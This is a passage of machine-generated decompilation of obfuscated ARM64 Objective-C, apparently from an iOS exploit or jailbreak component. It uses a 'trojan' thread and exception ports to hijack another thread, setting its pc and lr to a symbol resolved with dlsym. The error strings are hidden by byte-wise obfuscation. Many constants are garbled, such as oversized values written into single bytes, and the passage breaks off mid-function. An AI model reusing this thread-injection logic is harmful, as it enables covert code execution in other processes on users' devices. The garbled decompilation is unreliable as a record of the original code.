    *(uint64_t *)(frame + 0x84) = 0x101fa4d90;  /* 0x1013c2c04 */
    *(uint64_t *)(frame + 0x74) = 0x101fa4da0;  /* 0x1013c2c10 */
    *(uint64_t *)(frame + 0x64) = 0x101fa2ae0;  /* 0x1013c2c14 */
    *(uint64_t *)(frame + 0x60) = 0xbe;  /* 0x1013c2c1c */
    *(uint64_t *)(frame + 0x54) = 0x101fa4db0;  /* 0x1013c2c28 */
    *(uint64_t *)(frame + 0x44) = 0x101fa4dc0;  /* 0x1013c2c34 */
    *(uint64_t *)(frame + 0x34) = 0x101fa4dd0;  /* 0x1013c2c40 */
    *(uint64_t *)(frame + 0x24) = 0x101fa4de0;  /* 0x1013c2c4c */
    *(uint64_t *)(frame + 0x14) = 0x101fa4df0;  /* 0x1013c2c58 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013c2c5c */
    *(uint64_t *)(frame + 0x0) = 0xbe;  /* 0x1013c2c60 */
    if (((*(uint32_t *)(0x102083f14)) == 0x0 ) goto L_1013c2cf0;  /* 0x1013c2c68 */
    goto L_1013c2c6c;  /* 0x1013c2c68 */
    *(uint64_t *)(0x102083f14) = 0x1;  /* 0x1013c2c70 */
    *(uint64_t *)(frame + 0xa0) = self->_safeIdleParked;  /* 0x1013c2c7c */
    goto *(dispatch_101fa4d70[self->_safeIdleParked]);  /* table 101fa4d70, 64 entries; first: 0x1013c2c90, 0x1013c30e8, 0x1013c3190, 0x1013c2ca8, 0x1013c2ccc, 0x1013c3190 ... */  /* 0x1013c2c8c */
    *(uint64_t *)(frame + 0x90) = self->_creatingExtraThread;  /* 0x1013c2c94 */
    goto *(dispatch_101fa4d80[self->_creatingExtraThread]);  /* table 101fa4d80, 64 entries; first: 0x1013c3190, 0x1013c2ca8, 0x1013c2ccc, 0x1013c3190, 0x1013c3190, 0x1013c2ce8 ... */  /* 0x1013c2ca4 */
    *(uint64_t *)(frame + 0x80) = ((self->_secondExceptionPort) == 0x0 ? 1 : 0);  /* 0x1013c2cb8 */
    if (((self->_secondExceptionPort) == 0x0 ) goto L_1013c3190;  /* 0x1013c2cc8 */
    goto L_1013c2ccc;  /* 0x1013c2cc8 */
    *(uint64_t *)(frame + 0x70) = self->_cleanupPending;  /* 0x1013c2cd0 */
    goto *(dispatch_101fa4da0[self->_cleanupPending]);  /* table 101fa4da0, 64 entries; first: 0x1013c3190, 0x1013c2ce8, 0x1013c3178, 0x1013c30fc, 0x1013c311c, 0x1013c3178 ... */  /* 0x1013c2ce4 */
    goto L_1013c3190;  /* 0x1013c2cec */
L_1013c2cf0:;
    *(uint8_t *)(0x101fa0400) = 0x52;  /* 0x1013c2d0c */
    *(uint8_t *)(0x101fa0400 + 0x1) = (0x5d & ~ 0x80) | 0x80 ^ 0xb8;  /* 0x1013c2d30 */
    *(uint8_t *)(0x101fa0400 + 0x2) = (0x61 & ~ 0xc) | 0xc;  /* 0x1013c2d4c */
    *(uint8_t *)(0x101fa0400 + 0x3) = 0x6f;  /* 0x1013c2d5c */
    *(uint8_t *)(0x101fa0400 + 0x4) = 0x74;  /* 0x1013c2d68 */
    *(uint8_t *)(0x101fa0400 + 0x5) = 0x65;  /* 0x1013c2d78 */
    *(uint8_t *)(0x101fa0400 + 0x6) = 0x43;  /* 0x1013c2d88 */
    *(uint8_t *)(0x101fa0400 + 0x7) = 0x55555561;  /* 0x1013c2d94 */
    *(uint8_t *)(0x101fa0400 + 0x8) = 0x6c;  /* 0x1013c2da4 */
    *(uint8_t *)(0x101fa0400 + 0x9) = 0x6c;  /* 0x1013c2db4 */
    *(uint8_t *)(0x101fa0400 + 0xa) = 0x20;  /* 0x1013c2dc4 */
    *(uint8_t *)(0x101fa0400 + 0xb) = 0x73;  /* 0x1013c2dd4 */
    *(uint8_t *)(0x101fa0400 + 0xc) = 0x63;  /* 0x1013c2de8 */
    *(uint8_t *)(0x101fa0400 + 0xd) = 0xffffff66;  /* 0x1013c2df4 */
    *(uint8_t *)(0x101fa0400 + 0xe) = 0x75;  /* 0x1013c2e08 */
    *(uint8_t *)(0x101fa0400 + 0xf) = 0x20;  /* 0x1013c2e18 */
    *(uint8_t *)(0x101fa0400 + 0x10) = 0x69;  /* 0x1013c2e24 */
    *(uint8_t *)(0x101fa0400 + 0x11) = 0x64;  /* 0x1013c2e34 */
    *(uint8_t *)(0x101fa0400 + 0x12) = 0x6f;  /* 0x1013c2e4c */
    *(uint8_t *)(0x101fa0400 + 0x13) = 0x65;  /* 0x1013c2e58 */
    *(uint8_t *)(0x101fa0400 + 0x14) = 0x32;  /* 0x1013c2e70 */
    *(uint8_t *)(0x101fa0400 + 0x15) = (0x13 & ~ 0x15) | 0x4 ^ 0x75;  /* 0x1013c2e90 */
    *(uint8_t *)(0x101fa0400 + 0x16) = (0x50 | ~ 0xce) & 0xef;  /* 0x1013c2ea8 */
    *(uint8_t *)(0x101fa0400 + 0x17) = 0x7e;  /* 0x1013c2ec0 */
    *(uint8_t *)(0x101fa0400 + 0x18) = 0x65;  /* 0x1013c2ed0 */
    *(uint8_t *)(0x101fa0400 + 0x19) = 0x64;  /* 0x1013c2ee0 */
    *(uint8_t *)(0x101fa0400 + 0x1a) = 0x30;  /* 0x1013c2ef4 */
    *(uint8_t *)(0x101fa0400 + 0x1b) = 0x88888865;  /* 0x1013c2f00 */
    *(uint8_t *)(0x101fa0400 + 0x1c) = (0xec & ~ 0x94) | 0x10;  /* 0x1013c2f14 */
    *(uint8_t *)(0x101fa0400 + 0x1d) = 0x63;  /* 0x1013c2f24 */
    *(uint8_t *)(0x101fa0400 + 0x1e) = 0x30;  /* 0x1013c2f3c */
    *(uint8_t *)(0x101fa0400 + 0x1f) = 0x70;  /* 0x1013c2f4c */
    *(uint8_t *)(0x101fa0400 + 0x20) = 0x75;  /* 0x1013c2f64 */
    *(uint8_t *)(0x101fa0400 + 0x21) = (0x10 & ~ 0x79) | 0x69;  /* 0x1013c2f7c */
    *(uint8_t *)(0x101fa0400 + 0x22) = 0x7f;  /* 0x1013c2f90 */
    *(uint8_t *)(0x101fa0400 + 0x23) = 0x6f;  /* 0x1013c2fa4 */
    *(uint8_t *)(0x101fa0400 + 0x24) = (0x42 & ~ 0x62) | 0x20;  /* 0x1013c2fc0 */
    *(uint8_t *)(0x101fa0400 + 0x25) = 0x7d;  /* 0x1013c2fd8 */
    *(uint8_t *)(0x101fa0400 + 0x26) = (0x47 & ~ 0xbf) | 0xb8 ^ 0x96;  /* 0x1013c2ff8 */
    *(uint8_t *)(0x101fa0400 + 0x27) = 0x61;  /* 0x1013c3008 */
    *(uint8_t *)(0x101fa0400 + 0x28) = 0x76;  /* 0x1013c3014 */
    *(uint8_t *)(0x101fa0400 + 0x29) = 0x86 | (0x79 & ~ 0xe7);  /* 0x1013c3034 */
    *(uint8_t *)(0x101fa0400 + 0x2a) = 0x69;  /* 0x1013c3040 */
    *(uint8_t *)(0x101fa0400 + 0x2b) = (0x8d & ~ 0xe1) | 0x60;  /* 0x1013c305c */
    *(uint8_t *)(0x101fa0400 + 0x2c) = 0x65;  /* 0x1013c3070 */
    *(uint8_t *)(0x101fa0400 + 0x2d) = 0x55555562;  /* 0x1013c307c */
    *(uint8_t *)(0x101fa0400 + 0x2e) = ((self->_secondExceptionPort) == 0x0 ? 1 : 0) & ~ 0xdf | 0x4c;  /* 0x1013c3094 */
    *(uint8_t *)(0x101fa0400 + 0x2f) = 0x65;  /* 0x1013c30a0 */
    *(uint8_t *)(0x101fa0400 + 0x30) = 0x2e;  /* 0x1013c30b0 */
    *(uint8_t *)(0x101fa0400 + 0x31) = 0x0;  /* 0x1013c30c0 */
    *(uint64_t *)(self->_destroying) = 0x1;  /* 0x1013c30c8 */
    *(uint64_t *)(frame + 0xa0) = self->_safeIdleParked;  /* 0x1013c30d4 */
    goto *(*(uint64_t *)((*(uint64_t *)((dispatch_table_101fa4da0[self->_cleanupPending]) + 0x20)) + self->_safeIdleParked));  /* unresolved indirect jump */  /* 0x1013c30e4 */
    *(uint64_t *)(frame + 0x50) = self->_creatingExtraThread;  /* 0x1013c30e8 */
    goto *(dispatch_101fa4db0[self->_creatingExtraThread]);  /* table 101fa4db0, 64 entries; first: 0x1013c3178, 0x1013c30fc, 0x1013c311c, 0x1013c3178, 0x1013c313c, 0x1013c3178 ... */  /* 0x1013c30f8 */
    *(uint64_t *)(frame + 0x40) = ((self->_trojanThreadAddr) == 0x0 ? 1 : 0);  /* 0x1013c3108 */
    if (((self->_trojanThreadAddr) == 0x0 ) goto L_1013c3178;  /* 0x1013c3118 */
    goto L_1013c311c;  /* 0x1013c3118 */
    *(uint64_t *)(frame + 0x30) = ((self->_secondExceptionPort) == 0x0 ? 1 : 0);  /* 0x1013c3128 */
    if (((self->_secondExceptionPort) == 0x0 ) goto L_1013c3178;  /* 0x1013c3138 */
    goto L_1013c313c;  /* 0x1013c3138 */
    *(uint64_t *)(frame + 0x20) = self->_safeIdleHasException;  /* 0x1013c3140 */
    goto *(dispatch_101fa4de0[self->_safeIdleHasException]);  /* table 101fa4de0, 64 entries; first: 0x1013c3178, 0x1013c3154, 0x1013c3190, 0x1013c3178, 0x1013c326c, 0x1013c3294 ... */  /* 0x1013c3150 */
    *(uint64_t *)(frame + 0x10) = ((self->_safeIdleException) == 0x0 ? 1 : 0);  /* 0x1013c3160 */
    if (((self->_safeIdleException) == 0x0 ) goto L_1013c3178;  /* 0x1013c3174 */
    goto L_1013c3190;  /* 0x1013c3174 */
    [self setLastError:0x101fa0440];  /* 0x1013c3188 */
L_1013c3190:;
    return 0x0;  /* 0x1013c319c */
}

- (BOOL)hR9kD3pT6n:(void *)hR9kD3pT6n
{
    uint8_t frame[0x1c0];
    uint64_t r_3478;
    uint64_t t_3420;
    uint64_t t_3484;
    uint64_t t_34ac;
L_1013c31a0:;
    *(uint64_t *)(frame + 0x1a8) = 0x101fa4e00;  /* 0x1013c31cc */
    *(uint64_t *)(frame + 0x1a4) = ((*(uint32_t *)(0x102083f18)) == 0x0 ? 1 : 0);  /* 0x1013c31ec */
    *(uint64_t *)(frame + 0x198) = 0x101fa2ae0;  /* 0x1013c31f8 */
    *(uint64_t *)(frame + 0x194) = 0xc0;  /* 0x1013c3200 */
    *(uint64_t *)(frame + 0x188) = 0x101fa4e10;  /* 0x1013c320c */
    *(uint64_t *)(frame + 0x178) = 0x101fa4e20;  /* 0x1013c3218 */
    *(uint64_t *)(frame + 0x168) = 0x101fa4e30;  /* 0x1013c3224 */
    *(uint64_t *)(frame + 0x158) = 0x101fa4e40;  /* 0x1013c3230 */
    *(uint64_t *)(frame + 0x148) = 0x101fa4e50;  /* 0x1013c323c */
    *(uint64_t *)(frame + 0x138) = 0x101fa2ae0;  /* 0x1013c3240 */
    *(uint64_t *)(frame + 0x134) = 0xc7;  /* 0x1013c3248 */
    *(uint64_t *)(frame + 0x128) = 0x101fa4e60;  /* 0x1013c3254 */
    *(uint64_t *)(frame + 0x118) = 0x101fa2ae0;  /* 0x1013c3258 */
    *(uint64_t *)(frame + 0x114) = 0xc8;  /* 0x1013c3260 */
    if (((*(uint32_t *)(0x102083f18)) == 0x0 ) goto L_1013c3294;  /* 0x1013c3268 */
    goto L_1013c326c;  /* 0x1013c3268 */
    *(uint64_t *)(0x102083f18) = 0x1;  /* 0x1013c3270 */
    *(uint64_t *)(frame + 0x184) = self->_creatingExtraThread;  /* 0x1013c3280 */
    goto *(dispatch_101fa4e10[self->_creatingExtraThread]);  /* table 101fa4e10, 64 entries; first: 0x1013c3508, 0x1013c33ec, 0x1013c3508, 0x1013c3414, 0x1013c3448, 0x1013c3508 ... */  /* 0x1013c3290 */
    *(uint8_t *)(0x101fa046d) = 0xffffff70;  /* 0x1013c32ac */
    *(uint8_t *)(0x101fa046d + 0x1) = (0x13 & ~ 0xe8) | 0xe8 ^ 0xffffff8f;  /* 0x1013c32cc */
    *(uint8_t *)(0x101fa046d + 0x2) = 0x68;  /* 0x1013c32dc */
    *(uint8_t *)(0x101fa046d + 0x3) = 0x72;  /* 0x1013c32f0 */
    *(uint8_t *)(0x101fa046d + 0x4) = (0x24 & ~ 0x41) | 0x41;  /* 0x1013c330c */
    *(uint8_t *)(0x101fa046d + 0x5) = 0xa | (0xb4 & ~ 0x2a);  /* 0x1013c332c */
    *(uint8_t *)(0x101fa046d + 0x6) = 0x64;  /* 0x1013c333c */
    *(uint8_t *)(0x101fa046d + 0x7) = 0x5f;  /* 0x1013c334c */
    *(uint8_t *)(0x101fa046d + 0x8) = (0x79 & ~ 0x1c) | 0x4;  /* 0x1013c3368 */
    *(uint8_t *)(0x101fa046d + 0x9) = (0xe6 & ~ 0x9e) | 0x18;  /* 0x1013c3384 */
    *(uint8_t *)(0x101fa046d + 0xa) = (0xd1 & ~ 0xb8) | 0x28;  /* 0x1013c33a0 */
    *(uint8_t *)(0x101fa046d + 0xb) = 0xffffff74;  /* 0x1013c33ac */
    *(uint8_t *)(0x101fa046d + 0xc) = 0x7b;  /* 0x1013c33c0 */
    *(uint64_t *)(dispatch_table_101fa4e10[self->_creatingExtraThread]) = 0x1;  /* 0x1013c33c8 */
    *(uint64_t *)(frame + 0x184) = self->_creatingExtraThread;  /* 0x1013c33d8 */
    goto *(dispatch_101fa4e10[self->_creatingExtraThread]);  /* table 101fa4e10, 64 entries; first: 0x1013c3508, 0x1013c33ec, 0x1013c3508, 0x1013c3414, 0x1013c3448, 0x1013c3508 ... */  /* 0x1013c33e8 */
    /* 0x1013c33f8: ccmp x8, #0, #4, ne */
    *(uint64_t *)(frame + 0x174) = (hR9kD3pT6n != 0x0 ? 1 : 0);  /* 0x1013c3400 */
    if ((hR9kD3pT6n != 0x0 ) goto L_1013c3414;  /* 0x1013c3410 */
    goto L_1013c3508;  /* 0x1013c3410 */
    uint64_t t_3420 = (uint64_t)_dlsym(-2, 0x101fa046d);  /* 0x1013c3420 */
    *(uint64_t *)(frame + 0x164) = (t_3420 == 0x0 ? 1 : 0);  /* 0x1013c3434 */
    if ((t_3420 == 0x0 ) goto L_1013c3508;  /* 0x1013c3444 */
    goto L_1013c3448;  /* 0x1013c3444 */
    _memcpy((frame + 0x0) - 0x110, hR9kD3pT6n + 0x40, 0x110);  /* 0x1013c3454 */
    *(uint64_t *)((frame + 0x0) - 0x110) = 0;  /* 0x1013c3458 */
    id r_3478 = [self mN4xK7pD9s:self->_trojanThreadAddr withState:(frame + 0x0) - 0x110 pc:t_3420 lr:t_3420];  /* 0x1013c3478 */
    uint64_t t_3484 = sub_10100cb8c(hR9kD3pT6n, (frame + 0x0) - 0x110, self->_trojanThreadAddr, (frame + 0x0) - 0x110, t_3420, t_3420);  /* 0x1013c3484 */
    *(uint64_t *)(frame + 0x154) = t_3484;  /* 0x1013c3494 */
    goto *(dispatch_101fa4e40[t_3484]);  /* table 101fa4e40, 64 entries; first: 0x1013c3508, 0x1013c34a8, 0x1013c34cc, 0x1013c34fc, 0x1013c34a8, 0x1013c3508 ... */  /* 0x1013c34a4 */
    uint64_t t_34ac = sub_101418fa4(self->_trojanThreadAddr, (frame + 0x0) - 0x110, self->_trojanThreadAddr, (frame + 0x0) - 0x110, t_3420, t_3420);  /* 0x1013c34ac */
    *(uint64_t *)(frame + 0x144) = (t_34ac == 0x0 ? 1 : 0);  /* 0x1013c34b8 */
    if ((t_34ac == 0x0 ) goto L_1013c34fc;  /* 0x1013c34c8 */
    goto L_1013c34cc;  /* 0x1013c34c8 */
    _usleep(0x3e8);  /* 0x1013c34d0 */
    *(uint64_t *)(frame + 0x124) = 0x0;  /* 0x1013c34e8 */
    goto L_1013c34a8;  /* dispatch[0] */  /* 0x1013c34f8 */
    self->_creatingExtraThread = 0x100;  /* 0x1013c3500 */
    return 0x1;  /* 0x1013c3518 */
}

- (BOOL)cX5vN8mL2q:(int)cX5vN8mL2q
{
    uint8_t frame[0x1e0];
    uint64_t r_36c4;
    uint64_t t_3644;
    uint64_t t_3664;
    uint64_t t_3698;
L_1013c351c:;
    *(uint64_t *)(frame + 0x1d4) = 0x101fa4e70;  /* 0x1013c3540 */
    *(uint64_t *)(frame + 0x1d0) = self->_creatingExtraThread;  /* 0x1013c3548 */
    *(uint64_t *)(frame + 0x64) = 0x101fa4e80;  /* 0x1013c3558 */
    *(uint64_t *)(frame + 0x54) = 0x101fa4e90;  /* 0x1013c3564 */
    *(uint64_t *)(frame + 0x44) = 0x101fa4ea0;  /* 0x1013c3570 */
    *(uint64_t *)(frame + 0x34) = 0x101fa4eb0;  /* 0x1013c357c */
    *(uint64_t *)(frame + 0x24) = 0x101fa4ec0;  /* 0x1013c3588 */
    *(uint64_t *)(frame + 0x14) = 0x101fa2ae0;  /* 0x1013c3594 */
    *(uint64_t *)(frame + 0x10) = 0xcf;  /* 0x1013c359c */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013c35a0 */
    *(uint64_t *)(frame + 0x0) = 0xd0;  /* 0x1013c35ac */
    goto *(dispatch_101fa4e70[self->_creatingExtraThread]);  /* table 101fa4e70, 64 entries; first: 0x1013c36cc, 0x1013c35b8, 0x1013c35e0, 0x1013c36cc, 0x1013c3608, 0x1013c36cc ... */  /* 0x1013c35b4 */
    *(uint64_t *)(frame + 0x60) = ((self->_secondExceptionPort) == 0x0 ? 1 : 0);  /* 0x1013c35cc */
    if (((self->_secondExceptionPort) == 0x0 ) goto L_1013c36cc;  /* 0x1013c35dc */
    goto L_1013c35e0;  /* 0x1013c35dc */
    *(uint64_t *)(frame + 0x50) = ((self->_trojanThreadAddr) == 0x0 ? 1 : 0);  /* 0x1013c35f4 */
    if (((self->_trojanThreadAddr) == 0x0 ) goto L_1013c36cc;  /* 0x1013c3604 */
    goto L_1013c3608;  /* 0x1013c3604 */
    /* 0x1013c3608: movi v0.2d, #0000000000000000 */
    *(uint64_t *)(frame + 0x1ac) = q0;  /* 0x1013c360c */
    *(uint64_t *)(frame + 0x1b4) = q0;  /* 0x1013c360c */
    *(uint64_t *)(frame + 0x18c) = q0;  /* 0x1013c3610 */
    *(uint64_t *)(frame + 0x194) = q0;  /* 0x1013c3610 */
    *(uint64_t *)(frame + 0x16c) = q0;  /* 0x1013c3614 */
    *(uint64_t *)(frame + 0x174) = q0;  /* 0x1013c3614 */
    *(uint64_t *)(frame + 0x14c) = q0;  /* 0x1013c3618 */
    *(uint64_t *)(frame + 0x154) = q0;  /* 0x1013c3618 */
    *(uint64_t *)(frame + 0x12c) = q0;  /* 0x1013c361c */
    *(uint64_t *)(frame + 0x134) = q0;  /* 0x1013c361c */
    *(uint64_t *)(frame + 0x10c) = q0;  /* 0x1013c3620 */
    *(uint64_t *)(frame + 0x114) = q0;  /* 0x1013c3620 */
    *(uint64_t *)(frame + 0xec) = q0;  /* 0x1013c3624 */
    *(uint64_t *)(frame + 0xf4) = q0;  /* 0x1013c3624 */
    *(uint64_t *)(frame + 0xcc) = q0;  /* 0x1013c3628 */
    *(uint64_t *)(frame + 0xd4) = q0;  /* 0x1013c3628 */
    *(uint64_t *)(frame + 0xac) = q0;  /* 0x1013c362c */
    *(uint64_t *)(frame + 0xb4) = q0;  /* 0x1013c362c */
    *(uint64_t *)(frame + 0x8c) = q0;  /* 0x1013c3630 */
    *(uint64_t *)(frame + 0x94) = q0;  /* 0x1013c3630 */
    *(uint64_t *)(frame + 0x6c) = q0;  /* 0x1013c3634 */
    *(uint64_t *)(frame + 0x74) = q0;  /* 0x1013c3634 */
    uint64_t t_3644 = sub_10100cb50(self->_secondExceptionPort, frame + 0x6c, cX5vN8mL2q, 0x0, a4, a5);  /* 0x1013c3644 */
    *(uint64_t *)(frame + 0x40) = t_3644;  /* 0x1013c3648 */
    goto *(dispatch_101fa4ea0[t_3644]);  /* table 101fa4ea0, 64 entries; first: 0x1013c365c, 0x1013c36b4, 0x1013c36cc, 0x1013c3680, 0x1013c36cc, 0x1013c36b4 ... */  /* 0x1013c3658 */
    uint64_t t_3664 = sub_1013e0ce4(self->_trojanThreadAddr, 0xf503, cX5vN8mL2q, 0x0, a4, a5);  /* 0x1013c3664 */
    *(uint64_t *)(frame + 0x30) = t_3664;  /* 0x1013c366c */
    goto *(dispatch_101fa4eb0[t_3664]);  /* table 101fa4eb0, 64 entries; first: 0x1013c36cc, 0x1013c3680, 0x1013c36cc, 0x1013c36b4, 0x1013c4eb8, 0x1013c3988 ... */  /* 0x1013c367c */
    uint64_t t_3698 = sub_10100cb50(self->_secondExceptionPort, frame + 0x6c, (cX5vN8mL2q < 0x3e8 ? cX5vN8mL2q : 0x3e8), 0x0, a4, a5);  /* 0x1013c3698 */
    *(uint64_t *)(frame + 0x20) = t_3698;  /* 0x1013c36a0 */
    goto *(dispatch_101fa4ec0[t_3698]);  /* table 101fa4ec0, 64 entries; first: 0x1013c36cc, 0x1013c36b4, 0x1013c4eb8, 0x1013c3988, 0x1013c4ee8, 0x1013c5010 ... */  /* 0x1013c36b0 */
    id r_36c4 = [self hR9kD3pT6n:frame + 0x6c];  /* 0x1013c36c4 */
    return r_36c4;  /* 0x1013c36e0 */
}

- (int)zN6cJ2wR8h
{
    uint8_t frame[0x480];
    uint64_t r_4fc8;
    uint64_t r_5008;
    uint64_t r_51ac;
    uint64_t r_5244;
    uint64_t r_5370;
    uint64_t r_5494;
    uint64_t r_54ac;
    uint64_t t_505c;
    uint64_t t_50b0;
    uint64_t t_53b0;
    uint64_t t_5420;
    uint64_t t_5454;
    uint64_t v23_5058;
L_1013c36e4:;
    *(uint64_t *)(frame + 0x460) = *(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8));  /* 0x1013c371c */
    *(uint64_t *)(frame + 0x458) = 0x101fa4ed0;  /* 0x1013c372c */
    *(uint64_t *)(frame + 0x454) = ((*(uint32_t *)(0x102083f20)) == 0x0 ? 1 : 0);  /* 0x1013c3744 */
    *(uint64_t *)(frame + 0x448) = 0x101fa2ae0;  /* 0x1013c3758 */
    *(uint64_t *)(frame + 0x444) = 0xd2;  /* 0x1013c3760 */
    *(uint64_t *)(frame + 0x438) = 0x101fa4ee0;  /* 0x1013c376c */
    *(uint64_t *)(frame + 0x428) = 0x101fa4ef0;  /* 0x1013c3778 */
    *(uint64_t *)(frame + 0x418) = 0x101fa4f00;  /* 0x1013c3784 */
    *(uint64_t *)(frame + 0x408) = 0x101fa4f10;  /* 0x1013c3790 */
    *(uint64_t *)(frame + 0x3f8) = 0x101fa2ae0;  /* 0x1013c3794 */
    *(uint64_t *)(frame + 0x3f4) = 0x100;  /* 0x1013c379c */
    *(uint64_t *)(frame + 0x3e8) = 0x101fa4f20;  /* 0x1013c37a8 */
    *(uint64_t *)(frame + 0x3d8) = 0x101fa2ae0;  /* 0x1013c37ac */
    *(uint64_t *)(frame + 0x3d4) = 0x100;  /* 0x1013c37b0 */
    *(uint64_t *)(frame + 0x3c8) = 0x101fa2ae0;  /* 0x1013c37b4 */
    *(uint64_t *)(frame + 0x3c4) = 0xda;  /* 0x1013c37bc */
    *(uint64_t *)(frame + 0x3b8) = 0x101fa4f30;  /* 0x1013c37c8 */
    *(uint64_t *)(frame + 0x3a8) = 0x101fa2ae0;  /* 0x1013c37cc */
    *(uint64_t *)(frame + 0x3a4) = 0xdc;  /* 0x1013c37d4 */
    *(uint64_t *)(frame + 0x398) = 0x101fa4f40;  /* 0x1013c37e8 */
    *(uint64_t *)(frame + 0x388) = 0x101fa4f50;  /* 0x1013c37ec */
    *(uint64_t *)(frame + 0x378) = 0x101fa2ae0;  /* 0x1013c37f0 */
    *(uint64_t *)(frame + 0x374) = 0xdf;  /* 0x1013c37f8 */
    *(uint64_t *)(frame + 0x368) = 0x101fa2ae0;  /* 0x1013c37fc */
    *(uint64_t *)(frame + 0x364) = 0xe0;  /* 0x1013c3804 */
    *(uint64_t *)(frame + 0x358) = 0x101fa4f60;  /* 0x1013c3818 */
    *(uint64_t *)(frame + 0x348) = 0x101fa4f70;  /* 0x1013c381c */
    *(uint64_t *)(frame + 0x338) = 0x101fa4f80;  /* 0x1013c3828 */
    *(uint64_t *)(frame + 0x328) = 0x101fa2ae0;  /* 0x1013c382c */
    *(uint64_t *)(frame + 0x324) = 0xe4;  /* 0x1013c3834 */
    *(uint64_t *)(frame + 0x318) = 0x101fa4f90;  /* 0x1013c3848 */
    *(uint64_t *)(frame + 0x308) = 0x101fa4fa0;  /* 0x1013c384c */
    *(uint64_t *)(frame + 0x2f8) = 0x101fa4fb0;  /* 0x1013c3860 */
    *(uint64_t *)(frame + 0x2e8) = 0x101fa4fc0;  /* 0x1013c3864 */
    *(uint64_t *)(frame + 0x2d8) = 0x101fa2ae0;  /* 0x1013c3868 */
    *(uint64_t *)(frame + 0x2d4) = 0xee;  /* 0x1013c3878 */
    *(uint64_t *)(frame + 0x2c8) = 0x101fa4fd0;  /* 0x1013c387c */
    *(uint64_t *)(frame + 0x2b8) = 0x101fa4fe0;  /* 0x1013c3890 */
    *(uint64_t *)(frame + 0x2a8) = 0x101fa4ff0;  /* 0x1013c3894 */
    *(uint64_t *)(frame + 0x298) = 0x101fa5000;  /* 0x1013c38a8 */
    *(uint64_t *)(frame + 0x288) = 0x101fa5010;  /* 0x1013c38ac */
    *(uint64_t *)(frame + 0x278) = 0x101fa5020;  /* 0x1013c38b8 */
    *(uint64_t *)(frame + 0x268) = 0x101fa2ae0;  /* 0x1013c38bc */
    *(uint64_t *)(frame + 0x264) = 0xff;  /* 0x1013c38c4 */
    *(uint64_t *)(frame + 0x258) = 0x101fa5030;  /* 0x1013c38d0 */
    *(uint64_t *)(frame + 0x248) = 0x101fa2ae0;  /* 0x1013c38d4 */
    *(uint64_t *)(frame + 0x244) = 0xf2;  /* 0x1013c38dc */
    *(uint64_t *)(frame + 0x238) = 0x101fa5040;  /* 0x1013c38e8 */
    *(uint64_t *)(frame + 0x228) = 0x101fa2ae0;  /* 0x1013c38ec */
    *(uint64_t *)(frame + 0x224) = 0xf4;  /* 0x1013c38f4 */
    *(uint64_t *)(frame + 0x218) = 0x101fa5050;  /* 0x1013c3900 */
    *(uint64_t *)(frame + 0x208) = 0x101fa2ae0;  /* 0x1013c3904 */
    *(uint64_t *)(frame + 0x204) = 0xf6;  /* 0x1013c390c */
    *(uint64_t *)(frame + 0x1f8) = 0x101fa5060;  /* 0x1013c3920 */
    *(uint64_t *)(frame + 0x1e8) = 0x101fa5070;  /* 0x1013c3924 */
    *(uint64_t *)(frame + 0x1d8) = 0x101fa2ae0;  /* 0x1013c3928 */
    *(uint64_t *)(frame + 0x1d4) = 0xf9;  /* 0x1013c3930 */
    *(uint64_t *)(frame + 0x1c8) = 0x101fa2ae0;  /* 0x1013c3934 */
    *(uint64_t *)(frame + 0x1c4) = 0xfa;  /* 0x1013c393c */
    *(uint64_t *)(frame + 0x1b4) = 0xfc;  /* 0x1013c3944 */
    *(uint64_t *)(frame + 0x1b8) = 0x101fa2ae0;  /* 0x1013c3950 */
    *(uint64_t *)(frame + 0x1a8) = 0x101fa5080;  /* 0x1013c3954 */
    *(uint64_t *)(frame + 0x198) = 0x101fa5090;  /* 0x1013c3960 */
    *(uint64_t *)(frame + 0x188) = 0x101fa2ae0;  /* 0x1013c3964 */
    *(uint64_t *)(frame + 0x184) = 0xfe;  /* 0x1013c396c */
    *(uint64_t *)(frame + 0x178) = 0x101fa2ae0;  /* 0x1013c3970 */
    *(uint64_t *)(frame + 0x174) = 0xff;  /* 0x1013c3974 */
    *(uint64_t *)(frame + 0x168) = 0x101fa2ae0;  /* 0x1013c3978 */
    *(uint64_t *)(frame + 0x164) = 0x100;  /* 0x1013c397c */
    if (((*(uint32_t *)(0x102083f20)) == 0x0 ) goto L_1013c3988;  /* 0x1013c3984 */
    goto L_1013c4eb8;  /* 0x1013c3984 */
    *(uint8_t *)(0x101fa06b0) = 0x52;  /* 0x1013c39a4 */
    *(uint8_t *)(0x101fa06b0 + 0x1) = (0x70 & ~ 0x2d) | 0xd ^ 0x38;  /* 0x1013c39c0 */
    *(uint8_t *)(0x101fa06b0 + 0x2) = 0x6d;  /* 0x1013c39d0 */
    *(uint8_t *)(0x101fa06b0 + 0x3) = 0x6f;  /* 0x1013c39e0 */
    *(uint8_t *)(0x101fa06b0 + 0x4) = 0x74;  /* 0x1013c39f0 */
    *(uint8_t *)(0x101fa06b0 + 0x5) = 0x77777765;  /* 0x1013c39fc */
    *(uint8_t *)(0x101fa06b0 + 0x6) = (0xb1 | ~ 0xd) & 0x4f;  /* 0x1013c3a18 */
    *(uint8_t *)(0x101fa06b0 + 0x7) = 0x6f;  /* 0x1013c3a2c */
    *(uint8_t *)(0x101fa06b0 + 0x8) = 0x8888886c;  /* 0x1013c3a38 */
    *(uint8_t *)(0x101fa06b0 + 0x9) = 0x7d;  /* 0x1013c3a4c */
    *(uint8_t *)(0x101fa06b0 + 0xa) = 0x20;  /* 0x1013c3a5c */
    *(uint8_t *)(0x101fa06b0 + 0xb) = 0x63;  /* 0x1013c3a6c */
    *(uint8_t *)(0x101fa06b0 + 0xc) = 0xffffff6c;  /* 0x1013c3a78 */
    *(uint8_t *)(0x101fa06b0 + 0xd) = 0x65;  /* 0x1013c3a88 */
    *(uint8_t *)(0x101fa06b0 + 0xe) = 0x98;  /* 0x1013c3aa4 */
    *(uint8_t *)(0x101fa06b0 + 0xf) = 0x6f;  /* 0x1013c3abc */
    *(uint8_t *)(0x101fa06b0 + 0x10) = 0x75;  /* 0x1013c3ac8 */
    *(uint8_t *)(0x101fa06b0 + 0x11) = 0x7a;  /* 0x1013c3ae0 */
    *(uint8_t *)(0x101fa06b0 + 0x12) = 0x20;  /* 0x1013c3af0 */
    *(uint8_t *)(0x101fa06b0 + 0x13) = (0xe4 & ~ 0x94) | 0x10;  /* 0x1013c3b08 */
